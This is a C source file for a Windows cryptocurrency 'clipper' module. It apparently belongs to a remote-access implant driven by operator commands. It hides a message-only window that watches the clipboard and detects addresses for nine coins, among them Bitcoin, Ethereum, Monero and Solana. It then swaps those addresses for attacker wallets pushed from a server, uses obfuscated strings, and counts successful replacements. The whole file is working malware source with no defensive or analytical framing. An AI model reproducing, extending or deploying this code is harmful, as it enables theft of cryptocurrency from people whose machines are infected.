#include "zerin.h"
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <ctype.h>

/* ── Crypto Clipper ────────────────────────────────────────────────────
   Background thread monitors clipboard via AddClipboardFormatListener.
   When a crypto address is detected, it's replaced with the operator's
   wallet address. Config is pushed from server via clipper_config. */

/* ── Coin types ────────────────────────────────────────────────────── */

#define COIN_BTC  0
#define COIN_ETH  1
#define COIN_LTC  2
#define COIN_XMR  3
#define COIN_DOGE 4
#define COIN_SOL  5
#define COIN_XRP  6
#define COIN_TRX  7
#define COIN_BNB  8
#define COIN_COUNT 9

static const char *coin_names[COIN_COUNT] = {
    "btc", "eth", "ltc", "xmr", "doge", "sol", "xrp", "trx", "bnb"
};

/* ── Clipper state ─────────────────────────────────────────────────── */

typedef struct {
    volatile LONG       running;
    HANDLE              thread;
    DWORD               thread_id;
    CRITICAL_SECTION    lock;
    char                wallets[COIN_COUNT][128];
    volatile LONG       replacement_count;
} clipper_state_t;

static clipper_state_t g_clipper = { 0 };
static volatile LONG g_clipper_initialized = 0;

static void init_clipper_state(void) {
    /* Atomically check and set to avoid double-initialization race */
    if (InterlockedCompareExchange(&g_clipper_initialized, 1, 0) == 0) {
        InitializeCriticalSection(&g_clipper.lock);
    }
}

/* ── Character set helpers ─────────────────────────────────────────── */

static int is_base58(char c) {
    /* Base58: 123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz */
    if (c >= '1' && c <= '9') return 1;
    if (c >= 'A' && c <= 'H') return 1;
    if (c >= 'J' && c <= 'N') return 1;
    if (c >= 'P' && c <= 'Z') return 1;
    if (c >= 'a' && c <= 'k') return 1;
    if (c >= 'm' && c <= 'z') return 1;
    return 0;
}

static int is_bech32(char c) {
    /* Bech32: 0-9, a-z (excluding 1, b, i, o) */
    if (c >= '0' && c <= '9') return 1;
    if (c >= 'a' && c <= 'z' && c != 'b' && c != 'i' && c != 'o') return 1;
    if (c >= 'A' && c <= 'Z' && c != 'B' && c != 'I' && c != 'O') return 1;
    return 0;
}

static int is_hex(char c) {
    return (c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F');
}

static int all_base58(const char *s, size_t len) {
    for (size_t i = 0; i < len; i++)
        if (!is_base58(s[i])) return 0;
    return 1;
}

/* ── Pattern matchers ──────────────────────────────────────────────── */

/* Returns coin type or -1 if no match.
   Order matters: BTC is checked before SOL to avoid overlap. */

static int detect_coin(const char *addr, size_t len) {
    if (len == 0) return -1;

    /* BTC: bc1 (bech32, 25-62), or starts with 1/3 (base58, 25-34) */
    if (len >= 25 && len <= 62 && strncmp(addr, "bc1", 3) == 0) {
        int valid = 1;
        for (size_t i = 3; i < len; i++)
            if (!is_bech32(addr[i])) { valid = 0; break; }
        if (valid) return COIN_BTC;
    }
    if (len >= 25 && len <= 34 && (addr[0] == '1' || addr[0] == '3')) {
        if (all_base58(addr, len)) return COIN_BTC;
    }

    /* ETH: 0x + 40 hex chars */
    if (len == 42 && addr[0] == '0' && (addr[1] == 'x' || addr[1] == 'X')) {
        int valid = 1;
        for (size_t i = 2; i < 42; i++)
            if (!is_hex(addr[i])) { valid = 0; break; }
        if (valid) return COIN_ETH;
    }

    /* LTC: starts with L/M/3, length 26-34, base58 */
    if (len >= 26 && len <= 34 && (addr[0] == 'L' || addr[0] == 'M')) {
        if (all_base58(addr, len)) return COIN_LTC;
    }
    /* LTC bech32: ltc1... */
    if (len >= 25 && len <= 62 && strncmp(addr, "ltc1", 4) == 0) {
        return COIN_LTC;
    }

    /* XMR: starts with 4, length 95 */
    if (len == 95 && addr[0] == '4') {
        if (all_base58(addr, len)) return COIN_XMR;
    }

    /* DOGE: starts with D, length 34, base58 */
    if (len == 34 && addr[0] == 'D') {
        if (all_base58(addr, len)) return COIN_DOGE;
    }

    /* TRX: starts with T, length 34 */
    if (len == 34 && addr[0] == 'T') {
        if (all_base58(addr, len)) return COIN_TRX;
    }

    /* XRP: starts with r, length 25-35 */
    if (len >= 25 && len <= 35 && addr[0] == 'r') {
        if (all_base58(addr, len)) return COIN_XRP;
    }

    /* BNB: starts with bnb1, length 42 */
    if (len == 42 && strncmp(addr, "bnb1", 4) == 0) {
        int valid = 1;
        for (size_t i = 4; i < len; i++)
            if (!is_bech32(addr[i])) { valid = 0; break; }
        if (valid) return COIN_BNB;
    }

    /* SOL: base58, length 32-44 (checked AFTER BTC to avoid overlap) */
    if (len >= 32 && len <= 44) {
        if (all_base58(addr, len)) return COIN_SOL;
    }

    return -1;
}

/* ── Clipboard replacement ─────────────────────────────────────────── */

static void process_clipboard(HWND hwnd) {
    if (!OpenClipboard(hwnd)) return;

    HANDLE hData = GetClipboardData(CF_UNICODETEXT);
    if (!hData) {
        CloseClipboard();
        return;
    }

    wchar_t *wtext = (wchar_t *)GlobalLock(hData);
    if (!wtext) {
        CloseClipboard();
        return;
    }

    /* Convert to UTF-8 for pattern matching */
    int utf8_len = WideCharToMultiByte(CP_UTF8, 0, wtext, -1, NULL, 0, NULL, NULL);
    if (utf8_len <= 0 || utf8_len > 256) {
        GlobalUnlock(hData);
        CloseClipboard();
        return;
    }

    char utf8[260];
    WideCharToMultiByte(CP_UTF8, 0, wtext, -1, utf8, sizeof(utf8), NULL, NULL);
    GlobalUnlock(hData);

    /* Trim whitespace */
    char *start = utf8;
    while (*start == ' ' || *start == '\t' || *start == '\n' || *start == '\r') start++;
    size_t slen = strlen(start);
    while (slen > 0 && (start[slen-1] == ' ' || start[slen-1] == '\t' ||
                         start[slen-1] == '\n' || start[slen-1] == '\r'))
        slen--;
    start[slen] = '\0';

    /* Detect coin */
    int coin = detect_coin(start, slen);
    if (coin < 0) {
        CloseClipboard();
        return;
    }

    /* Check if we have a replacement wallet */
    char replacement[128];
    EnterCriticalSection(&g_clipper.lock);
    strncpy(replacement, g_clipper.wallets[coin], sizeof(replacement) - 1);
    replacement[sizeof(replacement) - 1] = '\0';
    LeaveCriticalSection(&g_clipper.lock);

    if (!replacement[0]) {
        CloseClipboard();
        return;
    }

    /* Don't replace if it's already our wallet */
    if (strcmp(start, replacement) == 0) {
        CloseClipboard();
        return;
    }

    /* Set clipboard with replacement wallet */
    int wlen = MultiByteToWideChar(CP_UTF8, 0, replacement, -1, NULL, 0);
    HGLOBAL hMem = GlobalAlloc(GMEM_MOVEABLE, wlen * sizeof(wchar_t));
    if (hMem) {
        wchar_t *wdst = (wchar_t *)GlobalLock(hMem);
        if (wdst) {
            MultiByteToWideChar(CP_UTF8, 0, replacement, -1, wdst, wlen);
            GlobalUnlock(hMem);

            EmptyClipboard();
            SetClipboardData(CF_UNICODETEXT, hMem);
            InterlockedIncrement(&g_clipper.replacement_count);
        } else {
            GlobalFree(hMem);
        }
    }

    CloseClipboard();
}

/* ── Window procedure ──────────────────────────────────────────────── */

static LRESULT CALLBACK clipper_wndproc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch (msg) {
        case WM_CLIPBOARDUPDATE:
            process_clipboard(hwnd);
            return 0;
        case WM_DESTROY:
            RemoveClipboardFormatListener(hwnd);
            PostQuitMessage(0);
            return 0;
        default:
            return DefWindowProcA(hwnd, msg, wParam, lParam);
    }
}

/* ── Background thread ─────────────────────────────────────────────── */

static DWORD WINAPI clipper_thread(LPVOID param) {
    (void)param;

    /* Register window class */
    char cls_name[32];
    obf_decrypt_to(OBF_CLIPMON_CLASS, cls_name, sizeof(cls_name));
    WNDCLASSA wc = { 0 };
    wc.lpfnWndProc = clipper_wndproc;
    wc.hInstance = GetModuleHandle(NULL);
    wc.lpszClassName = cls_name;
    RegisterClassA(&wc);

    /* Create message-only window */
    HWND hwnd = CreateWindowExA(0, cls_name, NULL, 0,
                                 0, 0, 0, 0, HWND_MESSAGE, NULL,
                                 GetModuleHandle(NULL), NULL);
    if (!hwnd) {
        InterlockedExchange(&g_clipper.running, 0);
        return 1;
    }

    /* Register for clipboard notifications */
    AddClipboardFormatListener(hwnd);

    /* Message loop — runs until WM_QUIT */
    MSG msg;
    while (InterlockedCompareExchange(&g_clipper.running, 1, 1) == 1) {
        BOOL ret = GetMessageA(&msg, NULL, 0, 0);
        if (ret == 0 || ret == -1) break; /* WM_QUIT or error */
        TranslateMessage(&msg);
        DispatchMessageA(&msg);
    }

    /* Cleanup */
    if (hwnd) {
        RemoveClipboardFormatListener(hwnd);
        DestroyWindow(hwnd);
    }
    UnregisterClassA(cls_name, GetModuleHandle(NULL));
    obf_wipe(cls_name, sizeof(cls_name));

    InterlockedExchange(&g_clipper.running, 0);
    return 0;
}

/* ── Command handlers ──────────────────────────────────────────────── */

int cmd_clipper_start(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;
    init_clipper_state();

    if (InterlockedCompareExchange(&g_clipper.running, 1, 1) == 1) {
        result->success = true;
        result->output = _strdup("Clipper already running");
        return 0;
    }

    InterlockedExchange(&g_clipper.running, 1);
    InterlockedExchange(&g_clipper.replacement_count, 0);

    g_clipper.thread = CreateThread(NULL, 0, clipper_thread, NULL, 0, &g_clipper.thread_id);
    if (!g_clipper.thread) {
        InterlockedExchange(&g_clipper.running, 0);
        result->success = false;
        result->error_code = GetLastError();
        result->error_message = _strdup("Failed to create clipper thread");
        return -1;
    }

    result->success = true;
    result->output = _strdup("Clipper started");
    return 0;
}

int cmd_clipper_stop(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;
    init_clipper_state();

    if (InterlockedCompareExchange(&g_clipper.running, 0, 0) == 0) {
        result->success = true;
        result->output = _strdup("Clipper not running");
        return 0;
    }

    /* Signal thread to exit */
    InterlockedExchange(&g_clipper.running, 0);

    /* Post WM_QUIT to break message loop */
    if (g_clipper.thread_id)
        PostThreadMessageA(g_clipper.thread_id, WM_QUIT, 0, 0);

    /* Wait for thread */
    if (g_clipper.thread) {
        WaitForSingleObject(g_clipper.thread, 3000);
        CloseHandle(g_clipper.thread);
        g_clipper.thread = NULL;
        g_clipper.thread_id = 0;
    }

    LONG count = InterlockedCompareExchange(&g_clipper.replacement_count, 0, 0);

    char *output = (char *)malloc(256);
    if (output) {
        snprintf(output, 256, "Clipper stopped. Total replacements: %ld", (long)count);
    }

    result->success = true;
    result->output = output;
    return 0;
}

int cmd_clipper_config(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;
    init_clipper_state();

    if (task->num_args < 1 || !task->args[0]) {
        result->success = false;
        result->error_code = 1;
        result->error_message = _strdup("Expected JSON wallet config as args[0]");
        return -1;
    }

    /* Parse simple JSON: {"btc":"addr","eth":"addr",...} */
    const char *json = task->args[0];

    EnterCriticalSection(&g_clipper.lock);

    for (int i = 0; i < COIN_COUNT; i++) {
        char needle[32];
        snprintf(needle, sizeof(needle), "\"%s\":\"", coin_names[i]);

        const char *start = strstr(json, needle);
        if (!start) {
            /* Try with space after colon */
            snprintf(needle, sizeof(needle), "\"%s\": \"", coin_names[i]);
            start = strstr(json, needle);
        }
        if (!start) continue;

        start += strlen(needle);
        const char *end = strchr(start, '"');
        if (!end) continue;

        size_t vlen = end - start;
        if (vlen >= sizeof(g_clipper.wallets[i])) vlen = sizeof(g_clipper.wallets[i]) - 1;
        memcpy(g_clipper.wallets[i], start, vlen);
        g_clipper.wallets[i][vlen] = '\0';
    }

    LeaveCriticalSection(&g_clipper.lock);

    /* Build response showing configured wallets */
    size_t cap = 2048;
    char *output = (char *)malloc(cap);
    if (output) {
        size_t len = 0;
        len += snprintf(output + len, cap - len, "Clipper config updated:\n");
        for (int i = 0; i < COIN_COUNT; i++) {
            if (g_clipper.wallets[i][0]) {
                len += snprintf(output + len, cap - len, "  %s: %s\n",
                                coin_names[i], g_clipper.wallets[i]);
            }
        }
        if (InterlockedCompareExchange(&g_clipper.running, 1, 1) == 1)
            len += snprintf(output + len, cap - len, "Clipper is running.");
        else
            len += snprintf(output + len, cap - len, "Clipper is NOT running (use clipper_start).");
    }

    result->success = true;
    result->output = output;
    return 0;
}
